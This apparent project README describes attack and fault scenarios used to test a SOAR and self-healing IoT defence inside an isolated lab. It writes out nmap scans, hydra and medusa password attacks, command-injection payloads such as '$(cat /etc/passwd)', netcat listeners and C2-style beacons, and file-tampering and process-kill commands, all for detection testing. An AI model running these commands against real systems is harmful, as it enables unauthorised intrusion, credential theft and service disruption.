# Controlled Attack and Fault Scenarios

## Scope and safety

These scenarios were executed to generate controlled telemetry and evaluate the project inside the isolated EVE-NG/Docker cyber range. The commands are not intended for public or third-party targets.

All network attacks originate from the Kali segment (`192.168.1.0/24`). The protected lateral-movement target documented in the final evaluation is `10.0.7.2`. Replace angle-bracket placeholders only with addresses in the isolated lab.

Guarded executable wrappers for the lower-impact reconnaissance, web/API, and
lateral-movement validation commands are available under [`scripts/`](scripts/).
They require explicit lab authorization, reject public targets, and generate
UTC-stamped evidence directories. High-rate flooding and password attacks
remain documentation-only to prevent accidental execution.

## Evidence model

| Label | Event | Source |
|---|---|---|
| T0 | Attack/fault launched | Script timestamp or manual record |
| T1 | Raw alert/event generated | Suricata EVE JSON, FortiGate syslog, host/honeypot log |
| T2 | Enriched event indexed | Elasticsearch document timestamp |
| T3 | SOAR decision produced | `soar-actions-*` or AI decision index |
| T4 | Response/containment executed | Executor/firewall log |
| T5 | Recovery completed | Self-healing log, when applicable |
| T6 | Outcome verified | Hash, process, service, connectivity, or action verification |
| T7 | Audit record stored | Elasticsearch/SQLite audit evidence |

An end-to-end scenario is successful only when every applicable stage is present and linked.

## SOAR-01 / CL-01: reconnaissance

```bash
nmap -sS -p 22,23,80,1883,2121,2222,2323,8080 <honeypot-IP> -oN soar01_run1.txt
nmap -A -p 2222,2323,1883,8080 <honeypot-IP> -oN soar01_run2.txt
nmap -sU -p 1883 <honeypot-IP> -oN soar01_run3.txt
```

Expected evidence includes Suricata scan/recon alerts, FortiGate forward-traffic records, attack-phase enrichment, a source-address-aware response record, verification, and audit storage.

![Reconnaissance command and IDS evidence extracted from the final project documentation](../screenshots/attacks/reconnaissance-evidence.jpg)

The evidence visibly contains SID `1000011` (`LOCAL RECON Slow TCP SYN Scan`) and SID `1000013` (`LOCAL RECON High-Risk Service Probe`). The repository's [final consolidated local rules](../network-infra/ids/local.rules) retain those identities and add the remaining source-documented attack-lifecycle coverage. See the adjacent [rule provenance note](../network-infra/ids/RULE_PROVENANCE.md) before treating the consolidated file as a historical byte-for-byte export.

## SOAR-02 / CL-02: SSH and Telnet brute force

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<honeypot-IP>:2222 -t 4 -vV
hydra -l admin -P /usr/share/wordlists/common_passwords.txt telnet://<honeypot-IP>:2323 -t 4
medusa -h <honeypot-IP> -u root -P /usr/share/wordlists/rockyou.txt -M ssh -n 2222 -t 2
```

The evaluation checks repeated failure counting, Suricata and Cowrie evidence, normalized `auth.result=failure`, correlation-window behavior, response/block/escalation state, and verification.

## SOAR-03 / CL-03: web and API probing

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  http-post-form://"<honeypot-IP>:8080/login:username=^USER^&password=^PASS^:Invalid"

for payload in '$(id)' '$(cat /etc/passwd)' '; ls -la' '`whoami`'; do
  curl -s -X POST http://<honeypot-IP>:8080/api/command -d "cmd=$payload"
done

gobuster dir -u http://<honeypot-IP>:8080 -w /usr/share/wordlists/dirb/common.txt
curl -v http://<honeypot-IP>:8080/config
curl -v http://<honeypot-IP>:8080/admin
```

Expected evidence preserves URL/payload context, source IP, web/exploitation classification, and the response tier selected for probing versus confirmed exploitation.

## SOAR-04 / CL-04: C2-like behavior

On Kali:

```bash
nc -lvnp 4444
```

From the controlled IoT segment:

```bash
for i in $(seq 1 6); do
  curl -s http://192.168.1.<kali>:4444/beacon?id=iot-device-01
  sleep 10
done

for i in $(seq 1 10); do
  host c2.malicious-domain.test 192.168.1.<kali>
  sleep 5
done

curl -H 'User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Mirai/1.0)' \
  http://192.168.1.<kali>:4444/cmd
```

This generates periodic HTTP/DNS behavior for Suricata, FortiGate, enrichment, destination-context, and block/escalation evaluation. The `.test` domain is intentionally non-production.

## SOAR-05: DoS-like traffic

The source evaluation executes controlled high-rate traffic against MQTT `1883` and HTTP `8080` to test Suricata volume evidence and rate-limit/containment decisions. Exact rates must remain within the isolated lab's capacity and be recorded with T0 timestamps. The repository does not recommend running flood commands outside this testbed.

## SOAR-06 / CL-05: lateral movement

After a simulated compromise, the source device performs internal probing toward `10.0.7.2`. The success criterion is not simply an IDS alert: the evidence must show detection, internal-destination context, containment or safe escalation, and verification using IDS, FortiGate, and action records.

## SOAR-07: high severity with incomplete context

This scenario tests safety behavior when severity is high but the evidence is incomplete. The correct result can be escalation rather than disruptive automation. The purpose is to verify that missing context does not cause an unjustified high-impact action.

## SH-001: file-integrity tampering

Six runs cover overwrite, append, and delete/recreate variations:

```bash
echo 'TAMPERED_CONTENT' > /path/to/monitored/config.json
echo '\n{"malicious": true}' >> /path/to/monitored/config.json
rm /path/to/monitored/config.json && echo '{"compromised": 1}' > /path/to/monitored/config.json
```

Evidence: hash mismatch, restored file, post-restore hash, SQLite record, JSON event, and service/credential outcome when applicable.

## SH-002 / CL-06: service failure

```bash
docker exec <iot-container> supervisorctl stop <service-name>
docker exec <iot-container> service <service-name> stop
docker exec <iot-container> kill -9 $(pgrep <service-process>)
```

Evidence: failed state, restart action, active-state verification, SQLite record, and `iot-selfheal-*` event. Six of six documented cases succeeded.

## SH-003 / CL-07: suspicious process

```bash
docker exec <iot-container> bash -c 'ncat -lvnp 4444 &'
docker exec <iot-container> bash -c 'while true; do :; done &'
docker exec <iot-container> bash -c 'cp /bin/bash /tmp/cryptominer && /tmp/cryptominer -i &'
```

The monitor may terminate or safely escalate depending on validation. Verification confirms the process state and the action record.

## SH-004: brute-force handling on the IoT node

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<iot-node-IP>:22 -t 4 -vV
```

Runs vary from below threshold to threshold-crossing and repeated escalation conditions. Detection and logging can be successful even where container restrictions make local `iptables` enforcement partial; this must be reported explicitly.

## SH-005: CVE decision handling

```bash
docker exec <iot-container> python3 /opt/self_healing/cve_scanner_agent.py
```

The six planned paths exercise critical, high, medium, low, failed-remediation, and multiple-CVE decisions. The final result table contains four evaluated CVE decision cases, three successful and one failed/partial. Automatic patching is safety-bounded; failure must be logged rather than ignored.

## Evidence checklist per run

- Exact command and tool version
- Run/scenario ID
- Source and target addresses
- T0-T7 timestamps where applicable
- Raw Suricata/FortiGate/honeypot/self-healing event
- Enriched Elasticsearch document ID
- Decision/action record
- Recovery or containment verification
- SQLite entry for local actions
- Kibana screenshot or saved search
- Final outcome: successful, partial, failed, or safely escalated
